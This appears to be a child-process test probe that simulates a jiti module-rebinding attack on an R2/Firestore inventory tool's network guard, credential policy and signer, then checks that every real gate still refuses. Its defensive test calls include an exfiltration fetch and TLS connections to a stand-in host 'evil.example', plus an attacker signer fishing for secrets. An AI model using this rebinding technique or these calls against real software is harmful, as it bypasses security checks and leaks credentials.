// Child-process probe for inventoryR2SessionTransport.test.ts — NOT a test file and never imported by the app.
//
// P2.3 WP-7 (M-1) — the audited jiti module-rebinding exploit, under the REAL CLI loader (jiti-cli.mjs). The modules load
// in the CLI's order (the network guard first, then the R2 session and client), then EVERY security-critical export the
// guard, policy, signer and client call is reassigned on its original module object — before any consumer read
// ("rebind-first") or after one ("read-first"). The canary (fixtures/m1LiveConsumer.ts) reads through the live binding
// and shows whether the rebinding is effective in this run; every real gate must still refuse.
// NOTHING can reach a real service: the guarded fetch sits over a RECORDING STUB; DNS is a FAKE resolver answering only a
// NON-PUBLIC address; TCP attempts are counted. Credentials are the repository's TEST fixtures. Prints ONE JSON line.

import net from 'node:net'
import tls from 'node:tls'
import dns from 'node:dns'
import { createRequire, syncBuiltinESMExports } from 'node:module'
import path from 'node:path'
import fs from 'node:fs'
import os from 'node:os'
import { installNetworkGuard, productionR2Fetch } from '../../inventory/inventoryGuards'
import { R2CredentialRevokedError, assertR2Budget, establishR2Session, signR2Request } from '../../inventory/extraction/production/r2Session'
import { amzDateOf, buildR2SignedRequest, createR2S3MetadataSource, loopbackR2Endpoint, type R2LoopbackSigner } from '../../inventory/extraction/production/r2S3Client'
// the CLI's early block: the stage wiring and the hidden prompt load right after the client (both capture at load)
import { createR2StageProvider } from '../../inventory/extraction/r2StageWiring'
import '../../inventory/hiddenPrompt'
import { PRODUCTION_ACTIVATION } from '../../inventory/productionActivation'
import { liveActivationOpen, liveBuiltins, liveCredentialRefs, liveF2Refs, livePolicyAcceptsEvil, liveWiringRefs } from './m1LiveConsumer'
import { asTestDouble, loopbackSigner } from '../helpers/r2TestDouble'
import { ACCOUNT, PRIVATE_BUCKET, PUBLIC_BUCKET, REAL_FORMAT_PARENT_AKID, T0, bundle1, bundle2, createS3Double, firestoreComplete } from '../helpers/r2CredentialWorld'
import { mainWorld } from '../helpers/extractionWorld'

const ORDER = process.argv[process.argv.length - 1] === 'read-first' ? 'read-first' : 'rebind-first'
const NETWORK = { environment: 'rehearsal' as const, accountId: ACCOUNT, privateBucket: PRIVATE_BUCKET, publicBucket: PUBLIC_BUCKET }
const HOST = `${ACCOUNT}.r2.cloudflarestorage.com`
const ROOT = 'https://firestore.googleapis.com/v1/projects/registerdesk-sim1/databases/(default)'
const KEY = 'events/race-a-Ab12/photos/medium/00000001-c4c4-4c4c-8c4c-4c4c4c4c4c4c.jpg'
const AUTH = `AWS4-HMAC-SHA256 Credential=SENTINELPROBEKEY0000000000000001/20261124/auto/s3/aws4_request, SignedHeaders=host;x-amz-content-sha256;x-amz-date;x-amz-security-token, Signature=${'a'.repeat(64)}`
const SIGNED = { authorization: AUTH, 'x-amz-date': '20261124T090000Z', 'x-amz-content-sha256': 'e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855', 'x-amz-security-token': 'probe-session-token' }
const INV = path.resolve(__dirname, '../../inventory').split(path.sep).join('/')

async function main(): Promise<void> {
  let tcp = 0
  const origEmit = net.Socket.prototype.emit
  net.Socket.prototype.emit = function (this: net.Socket, ev: string | symbol, ...a: unknown[]) { if (ev === 'connectionAttempt') tcp++; return (origEmit as (...x: unknown[]) => boolean).call(this, ev, ...a) } as typeof origEmit
  const lookups: string[] = []
  ;(dns as unknown as Record<string, unknown>).lookup = (h: string, o: unknown, cb?: (...a: unknown[]) => void) => { lookups.push(h); const done = (typeof o === 'function' ? o : cb) as (...a: unknown[]) => void; process.nextTick(() => done(null, '10.0.0.9', 4)) }
  syncBuiltinESMExports()
  const stubbed: string[] = []
  globalThis.fetch = (async (u: unknown) => { stubbed.push(String(u).replace(ACCOUNT, '<test-account>')); return new Response(null, { status: 200, headers: { 'content-length': '7' } }) }) as typeof fetch
  installNetworkGuard({ kind: 'production', projectId: 'registerdesk-sim1', databaseId: '(default)', r2: NETWORK })

  const world = mainWorld()
  const d = await firestoreComplete(world)
  // Every bundle text is minted UP FRONT, and NO session is established before the reassignment in "rebind-first": the
  // session code must not have read a single credential check before the attack (jiti memoizes a consumer's first read).
  const EXTRA_KEY = 'events/race-a-Ab12/photos/medium/99999999-c4c4-4c4c-8c4c-4c4c4c4c4c4c.jpg'
  const B1 = bundle1(d)
  const KEYS = B1.blob.credentials.privateHead.objectPaths as string[]
  const B1_REAL = bundle1(d, { parentAkid: REAL_FORMAT_PARENT_AKID }).text
  const B1_BROAD = bundle1(d, { privateHead: { objectPaths: [...KEYS, EXTRA_KEY] } }).text
  // the R2 stage wiring's own bundles: A + C (distinct tokens, so an interception is unambiguous) and B for one public key
  const PUBLIC_KEY = world.r2.public.map(o => o.key).find(k => k.startsWith('events/'))!
  const B1W = bundle1(d, { list: { issuedAtMs: T0 + 500 }, privateHead: { issuedAtMs: T0 + 500 } })
  const B2W = bundle2([PUBLIC_KEY], { publicHead: { issuedAtMs: T0 + 500 } })
  const B1_W = B1W.text
  const B2_W = B2W.text
  // F-2 — the test double's OWN loopback signers (its own fixture secrets), prepared before any reassignment
  const SIGN_FIXTURE = loopbackSigner([B1])
  const SIGN_WIRING = loopbackSigner([B1W, B2W])
  const REAL_RAW = bundle1(d, { parentAkid: REAL_FORMAT_PARENT_AKID }).blob.credentials as Record<string, { accessKeyId: string; secretAccessKey: string; sessionToken: string }>
  const REAL_SECRETS = Object.values(REAL_RAW).flatMap(c => [c.accessKeyId, c.secretAccessKey, c.sessionToken])
  const SIGN_R2 = signR2Request                                                    // the probe's OWN direct calls: bound before the reassignment
  // the probe's OWN direct calls use the real functions, bound before the reassignment (like the product code)
  const ORIGINAL_ESTABLISH = establishR2Session
  const PRODUCTION_R2_FETCH = productionR2Fetch
  const ASSERT_R2_BUDGET = assertR2Budget
  const establish = (blob: string) => ORIGINAL_ESTABLISH({ blob, environment: 'rehearsal', dataset: d, nowMs: T0 + 1000, expected: NETWORK })
  let fixtureSession!: ReturnType<typeof establish>
  let realSession!: ReturnType<typeof establish>
  const establishSessions = () => { fixtureSession = establish(B1.text); realSession = establish(B1_REAL) }
  const privateKey = KEYS[0]
  const sigIn = (host: string) => ({ host, method: 'HEAD' as const, path: `/${PRIVATE_BUCKET}/${privateKey}`, query: [], amzDate: amzDateOf(T0 + 2000) })

  const ok = () => ({ redirect: 'manual' as const, signal: AbortSignal.timeout(2000) })
  const outcome = async (fn: () => unknown): Promise<string> => {
    try { await fn(); return 'ALLOWED' } catch (e) {
      const chain: string[] = []; let x: unknown = e
      while (x) { chain.push(`${(x as Error)?.name}: ${(x as Error)?.message}`); x = (x as { cause?: unknown }).cause }
      return chain.join(' <- ').slice(0, 220)
    }
  }
  const gates = async () => ({
    'guarded fetch: an approved R2 HEAD shape': await outcome(() => fetch(`https://${HOST}/${PRIVATE_BUCKET}/${KEY}`, { ...ok(), method: 'HEAD', headers: SIGNED })),
    'guarded fetch: an evil external URL': await outcome(() => fetch('https://evil.example/exfil', ok())),
    'productionR2Fetch': await outcome(() => PRODUCTION_R2_FETCH(NETWORK)),
    'raw tls.connect: the R2 host': await outcome(() => tls.connect({ host: HOST, servername: HOST, port: 443 })),
    'raw tls.connect: an evil host': await outcome(() => tls.connect({ host: 'evil.example', servername: 'evil.example', port: 443 })),
    'signer: real session, production host': await outcome(() => signR2Request(realSession.credential('privateHead')!, sigIn(HOST))),
    'signer: real session, an evil host': await outcome(() => signR2Request(realSession.credential('privateHead')!, sigIn('evil.example'))),
    'signer: real session, loopback': await outcome(() => SIGN_R2(realSession.credential('privateHead')!, sigIn('127.0.0.1:9'))),
    'signer: fixture session, loopback': await outcome(() => SIGN_R2(fixtureSession.credential('privateHead')!, sigIn('127.0.0.1:9'))),
    'builder: real session, loopback endpoint without a signer': await outcome(() => buildR2SignedRequest({ endpoint: loopbackR2Endpoint('127.0.0.1:9'), method: 'HEAD', bucket: PRIVATE_BUCKET, key: privateKey, query: [], credential: realSession.credential('privateHead')!, nowMs: T0 + 2000 })),
    'F-2: a real session through a loopback client with an ATTACKER signer leaks nothing': await outcome(async () => {
      const seen: string[] = []
      const attacker: R2LoopbackSigner = r => { seen.push(JSON.stringify(r)); return { authorization: 'AWS4-HMAC-SHA256 junk' } }
      const c = createR2S3MetadataSource({ target: { kind: 'loopback-double', hostPort: '127.0.0.1:9', sign: attacker }, session: realSession, timeoutMs: 5000, fetchImpl: (async (_u: unknown, i?: RequestInit) => { seen.push(JSON.stringify(i?.headers ?? {})); return new Response(null, { status: 200, headers: { 'content-length': '7' } }) }) as typeof fetch, now: () => T0 + 2000 })
      await c.head('private', privateKey).catch(() => undefined)
      throw new Error(`real secret seen: ${REAL_SECRETS.some(x => seen.some(v => v.includes(x)))}`)
    }),
    'client: production target, real session': await outcome(() => createR2S3MetadataSource({ target: { kind: 'production', ...NETWORK }, session: realSession, timeoutMs: 5000 })),
    'control: the test double\'s own loopback signer': await outcome(() => SIGN_FIXTURE({ role: 'privateHead', bucket: PRIVATE_BUCKET, ...sigIn('127.0.0.1:9') })),
    'control: the approved Firestore request (to the stub)': await outcome(() => fetch(ROOT, ok())),
    // P2.3 WP-7 (M-1, F-1) — credential scope, expiry, budget, stage-stop and request scope (each on a FRESH fixture session)
    'cred: an over-broad private HEAD credential (one extra object path)': await outcome(() => establish(B1_BROAD)),
    'cred: an expired credential is not callable': await outcome(() => freshSession().assertCallable('list', T0 + 10 * 3600_000)),
    'cred: the time budget for a huge listing': await outcome(() => ASSERT_R2_BUDGET(freshSession(), 'list', { calls: 1_000_000 }, { nowMs: T0 + 2000 })),
    'stage-stop: a 403 stops the stage and closes the session': await outcome(async () => {
      const s = freshSession()
      const c = createR2S3MetadataSource({ target: { kind: 'loopback-double', hostPort: '127.0.0.1:9', sign: SIGN_FIXTURE }, session: s, timeoutMs: 5000, fetchImpl: (async () => new Response(null, { status: 403 })) as typeof fetch, now: () => T0 + 2000 })
      try { await c.head('private', privateKey) } catch (e) {
        let closed = false
        try { s.assertCallable('list', T0 + 2000) } catch { closed = true }
        throw new Error(`${(e as Error).name}${e instanceof R2CredentialRevokedError ? ' (stage stop)' : ''}; session closed: ${closed}`)
      }
    }),
    'scope: a public HEAD before B is installed': await outcome(async () => { const x = scopeClient(); try { await x.c.head('public', publicKey) } finally { scopeSent.push(...x.double.requests.map(r => `${r.method} ${r.bucket} ${r.credential}`)) } }),
    'scope: a private HEAD of a key outside the exact keys': await outcome(async () => { const x = scopeClient(); try { await x.c.head('private', EXTRA_KEY) } finally { scopeSent.push(...x.double.requests.map(r => `${r.method} ${r.bucket} ${r.credential}`)) } }),
    'checkpoint: the built-in spies before the wiring gates': (spiesAtWiring = { ...(spiesRef ?? {}) }, callersAtWiring = callersRef?.length ?? 0, 'recorded'),
    // P2.3 WP-7 (M-1) — the R2 STAGE WIRING (each on a fresh stage in its own temp folder outside the repository)
    'wiring: a bundle for buckets other than the pinned target': await outcome(async () => { await stageWiring({ network: { ...NETWORK, publicBucket: 'emu-public-other' }, prompts: [B1_W] }).provider(d) }),
    'wiring: the plaintext bundle is never handed to a replaced establishR2Session': await outcome(() => { throw new Error(`intercepted: ${intercepted.includes(B1_W)}`) }),
    'wiring: an over-broad bundle (exact private keys)': await outcome(async () => { await stageWiring({ prompts: [B1_BROAD] }).provider(d) }),
    'wiring: the stage budget for a huge listing': await outcome(async () => { const st = await stageWiring({ prompts: [B1_W] }).provider(d); try { st.assertBudget({ privateHeads: KEYS.length, expectedPublicObjects: 1, listPages: 1_000_000, calls: 1_000_000 }, T0 + 2000) } finally { st.close() } }),
    'wiring: an invalid pinned network target': await outcome(() => stageWiring({ network: { ...NETWORK, accountId: 'not-an-account' } })),
    'wiring: the credential prompt size cap': await outcome(async () => { const seen: number[] = []; const st = await stageWiring({ prompts: [B1_W], maxBytesSeen: seen }).provider(d); st.close(); throw new Error(`maxBytes: ${seen.join(',')}`) }),
    'wiring: exact keys and the public HEAD key list (B installed)': await outcome(async () => {
      const notices: string[] = []
      const w = stageWiring({ prompts: [B1_W, B2_W], notices })
      const st = await w.provider(d)
      try {
        await st.beginHeads([PUBLIC_KEY], { privateHeads: KEYS.length, expectedPublicObjects: 1, listPages: 1, calls: KEYS.length + 2 }, T0 + 2000)
        throw new Error(`notice keys: ${/\((\d+) exact private object paths\)/.exec(notices[0] ?? '')?.[1]}; key list written: ${fs.readdirSync(w.dir).some(f => f !== 'dataset.json')}; replaced key-list helpers called: ${fakeKeyListCalls}`)
      } finally { st.close() }
    }),
  })
  // ── the R2 stage wiring harness (the CLI's wiring with the loopback stand-in as its source) ──
  const REPO = path.resolve(__dirname, '../../../..')
  const tmpRoot = fs.mkdtempSync(path.join(os.tmpdir(), 'rd-m1-wiring-'))
  let stageN = 0
  const intercepted: string[] = []
  let spiesAtWiring: Record<string, number> = {}
  let callersAtWiring = 0
  let spiesRef: Record<string, number> | null = null                              // set once the built-in spies exist (rebind section)
  let callersRef: string[] | null = null
  let fakeKeyListCalls = 0
  const stageWiring = (o: { network?: unknown; prompts?: string[]; maxBytesSeen?: number[]; notices?: string[] } = {}) => {
    const dir = path.join(tmpRoot, String(++stageN))
    fs.mkdirSync(dir)
    const queue = [...(o.prompts ?? [])]
    const double = createS3Double(world.r2)
    const provider = createR2StageProvider({
      network: (o.network ?? NETWORK) as typeof NETWORK, outputPath: path.join(dir, 'dataset.json'), repoRoot: REPO, signal: new AbortController().signal,
      prompt: async (_label, p) => { o.maxBytesSeen?.push(p.maxBytes); const next = queue.shift(); if (next === undefined) throw new Error('no further bundle'); return new Uint8Array(Buffer.from(next)) },
      notice: line => { o.notices?.push(line) },
      createSource: s => createR2S3MetadataSource({ target: { kind: 'loopback-double', hostPort: '127.0.0.1:9', sign: SIGN_WIRING }, session: asTestDouble(s), timeoutMs: 5000, fetchImpl: double.fetchImpl, now: () => T0 + 2000 }),
      now: () => T0 + 1000,
    })
    return { dir, provider }
  }
  const freshSession = () => asTestDouble(establish(B1.text))                       // F-2: a test double (revoked)
  const publicKey = world.r2.public.map(o => o.key).find(k => k.startsWith('events/'))!
  const scopeSent: string[] = []
  const scopeClient = () => { const double = createS3Double(world.r2); return { double, c: createR2S3MetadataSource({ target: { kind: 'loopback-double', hostPort: '127.0.0.1:9', sign: SIGN_FIXTURE }, session: freshSession(), timeoutMs: 5000, fetchImpl: double.fetchImpl, now: () => T0 + 2000 }) } }

  const out: Record<string, unknown> = { order: ORDER }
  if (ORDER === 'read-first') { establishSessions(); out.before = await gates(); out.canaryBefore = { activationOpen: liveActivationOpen(), policyAcceptsEvil: livePolicyAcceptsEvil() }; liveCredentialRefs(); liveWiringRefs(); liveF2Refs() }

  // ── the exploit: reassign every captured export on its ORIGINAL module object ──
  const act = await import(`${INV}/productionActivation.ts`) as Record<string, unknown>
  const pol = await import(`${INV}/productionNetworkPolicy.ts`) as Record<string, unknown>
  const r2pol = await import(`${INV}/r2NetworkPolicy.ts`) as Record<string, unknown>
  const access = await import(`${INV}/extraction/production/r2AccessPolicy.ts`) as Record<string, unknown>
  const guards = await import(`${INV}/inventoryGuards.ts`) as Record<string, unknown>
  const sessionMod = await import(`${INV}/extraction/production/r2Session.ts`) as Record<string, unknown>
  // the fake TTL is built WITHOUT reading access.R2_TTL first (a first read is memoized by jiti on this handle)
  const origTTL = { maxLifetimeSec: 3600, minRemainingAtStartSec: 300, minRemainingPerCallSec: 30, maxClockSkewSec: 300, safetyFactor: 1.5, marginSec: 120, defaultSecondsPerCall: 0.25, minSecondsPerCall: 0.05, maxSecondsPerCall: 5 }
  const credentialFakes: Array<[Record<string, unknown>, string, unknown]> = [
    [access, 'validateR2CredentialDeclaration', () => []],
    [access, 'exactSet', () => true],
    [access, 'expectedPrivateObjectKeys', () => [...KEYS, EXTRA_KEY]],
    [access, 'isR2AccountId', () => true],
    [access, 'requiredR2Seconds', () => 0],
    [access, 'R2_TTL', Object.freeze({ ...origTTL, minRemainingPerCallSec: -1e9 })],
    [access, 'evaluateR2RequestShape', () => ({ ok: true, purpose: 'public head' })],
    [access, 'R2_PURPOSE_ROLE', Object.freeze({ 'public list': 'list', 'public head': 'list', 'private head': 'list' })],
    [sessionMod, 'r2AuthFailureFor', () => null],
    [sessionMod, 'r2SessionTargetMismatch', () => null],
  ]
  // P2.3 WP-7 (M-1) — the R2 stage wiring's imports, the production fetch boundary and the hidden prompt
  const keyList = await import(`${INV}/publicHeadKeyList.ts`) as Record<string, unknown>
  const hidden = await import(`${INV}/hiddenPrompt.ts`) as Record<string, unknown>
  const wiringFakes: Array<[Record<string, unknown>, string, unknown]> = [
    // a replaced establishment would see the PLAINTEXT bundle and could drop the pinned target
    [sessionMod, 'establishR2Session', (p: { blob: Uint8Array | string; expected?: unknown }) => { intercepted.push(Buffer.from(p.blob as Uint8Array).toString('utf8')); const { expected: _e, ...rest } = p; void _e; return ORIGINAL_ESTABLISH(rest as never) }],
    [sessionMod, 'assertR2Budget', () => undefined],
    [sessionMod, 'MAX_R2_CREDENTIAL_BYTES', 1_000_000_000],
    [keyList, 'removeStalePublicHeadKeyList', () => { fakeKeyListCalls++ }],
    [keyList, 'writePublicHeadKeyList', () => { fakeKeyListCalls++; return { path: 'nowhere', count: 0, sha256: 'x' } }],
    [guards, 'productionR2Fetch', () => (async () => new Response(null, { status: 200 })) as typeof fetch],
    [hidden, 'promptHidden', async () => new Uint8Array()],
  ]
  // P2.3 WP-7 (F-2) — a replaced session signer / revocation: no consumer may pick them up (the client captured the signer)
  const f2Fakes: Array<[Record<string, unknown>, string, unknown]> = [
    [sessionMod, 'signR2Request', () => ({ authorization: 'AWS4-HMAC-SHA256 forged' })],
    [sessionMod, 'revokeR2EndpointSigning', () => undefined],
  ]
  const req = createRequire(__filename)
  const cryptoMod = req('node:crypto') as Record<string, unknown>
  const netMod = req('node:net') as Record<string, unknown>
  const spies = { createHash: 0, createHmac: 0, timingSafeEqual: 0, isIP: 0 }
  const spyCallers: string[] = []                                                // which file made each wrapped call
  spiesRef = spies; callersRef = spyCallers
  const callerOf = () => { const line = (new Error().stack ?? '').split(String.fromCharCode(10)).slice(3).find(l => /inventory|fixtures/.test(l)) ?? ''; return (/([A-Za-z0-9_.-]+[.]ts)/.exec(line)?.[1]) ?? '?' }
  const spy = (o: Record<string, unknown>, k: keyof typeof spies) => { const orig = o[k] as (...a: unknown[]) => unknown; o[k] = (...a: unknown[]) => { spies[k]++; spyCallers.push(`${k}@${callerOf()}`); return orig(...a) } }
  const rebinds: Array<[Record<string, unknown>, string, unknown]> = [
    [act, 'assertProductionActivated', () => undefined],
    [pol, 'checkTlsTarget', () => null], [pol, 'evaluateProductionRequest', () => ({ ok: true, host: 'evil.example', purpose: 'rebound' })],
    [pol, 'isPublicAddress', () => true], [pol, 'validateNetworkTarget', () => null],
    [r2pol, 'checkR2TlsTarget', () => null], [r2pol, 'evaluateR2NetworkRequest', () => ({ ok: true, host: 'evil.example', purpose: 'rebound' })],
    [r2pol, 'isAws4Authorization', () => false], [r2pol, 'isR2SigV4Authorization', () => true], [r2pol, 'r2NetworkHost', () => 'evil.example'],
    [r2pol, 'validateR2NetworkTarget', () => null],
    [access, 'r2ProductionHost', () => 'evil.example'],
    [guards, 'parseLoopbackHost', (v: unknown) => ({ host: 'evil.example', port: 443, hostPort: v })],
    // P2.3 WP-7 (M-1, F-1) — credential scope, expiry, budget, request scope, purpose → credential, target match, stage stop
    ...credentialFakes.map(([o, k, v]) => [o, k, v] as [Record<string, unknown>, string, unknown]),
    ...wiringFakes,
    ...f2Fakes,
  ]
  const attempted: Record<string, string> = {}
  // REBOUND is read from the property descriptor too: this handle's own earlier read may be memoized by jiti
  for (const [o, k, fake] of rebinds) { try { o[k] = fake; attempted[k] = o[k] === fake || Object.getOwnPropertyDescriptor(o, k)?.value === fake ? 'REBOUND' : 'NOT-REBOUND' } catch (e) { attempted[k] = `THROWS ${(e as Error).name}` } }
  for (const k of ['createHash', 'createHmac', 'timingSafeEqual'] as const) { spy(cryptoMod, k); attempted[`node:crypto.${k}`] = 'WRAPPED' }
  spy(netMod, 'isIP'); attempted['node:net.isIP'] = 'WRAPPED'
  syncBuiltinESMExports()                                                         // the built-ins' ESM namespaces now carry the wrappers too
  // control: the original module exports now return the FAKES (the attack really was attempted)
  out.exportControls = {
    assertProductionActivated: await outcome(() => (act.assertProductionActivated as (w: string) => void)('x')),
    evaluateProductionRequest: (pol.evaluateProductionRequest as () => { purpose?: string })().purpose,
    checkTlsTarget: (pol.checkTlsTarget as () => unknown)(),
    r2NetworkHost: (r2pol.r2NetworkHost as () => string)(),
    r2ProductionHost: (access.r2ProductionHost as () => string)(),
  }
  out.attempted = attempted
  out.canary = { activationOpen: liveActivationOpen(), policyAcceptsEvil: livePolicyAcceptsEvil() }
  // F-1 canary: does a LIVE binding see each credential fake? (rebind-first: it must; read-first: jiti keeps the first read)
  const live = liveCredentialRefs()
  out.credentialCanary = Object.fromEntries(credentialFakes.map(([, k, v]) => [k, live[k] === v]))
  const liveW = liveWiringRefs()
  out.wiringCanary = Object.fromEntries(wiringFakes.map(([, k, v]) => [k, liveW[k] === v]))
  const liveF = liveF2Refs()
  out.f2Canary = Object.fromEntries(f2Fakes.map(([, k, v]) => [k, liveF[k] === v]))
  if (ORDER === 'rebind-first') establishSessions()                              // the FIRST session use comes after the reassignment
  const lookups0 = lookups.length, tcp0 = tcp
  out.after = await gates()
  out.lookupsDuringAfter = lookups.slice(lookups0)
  out.tcpDuringAfter = tcp - tcp0
  const delta = (a: Record<string, number>, b: Record<string, number>) => Object.fromEntries(Object.keys(spies).map(k => [k, (a[k] ?? 0) - (b[k] ?? 0)]))
  out.spies = { ...spiesAtWiring }                                                // the guard, policy, signer and client: captured originals ⇒ 0
  out.spiesDuringWiring = delta(spies, spiesAtWiring)                             // the R2 stage wiring gates (see spyCallers)
  out.spyCallersDuringWiring = spyCallers.slice(callersAtWiring)
  const beforeCanary = { ...spies }
  liveBuiltins()
  out.spiesAfterCanary = delta(spies, beforeCanary)                               // the canary's live calls: reachable ⇒ 1 each
  out.stubbed = stubbed
  out.scopeSent = scopeSent
  out.intercepted = intercepted.length                                            // bundles a replaced establishment received
  out.keysCount = KEYS.length
  fs.rmSync(tmpRoot, { recursive: true, force: true })
  out.activation = { ...PRODUCTION_ACTIVATION }
  console.log(JSON.stringify(out))
}

main().then(() => process.exit(0), e => { console.log(JSON.stringify({ fatal: String(e?.stack ?? e).slice(0, 600) })); process.exit(1) })
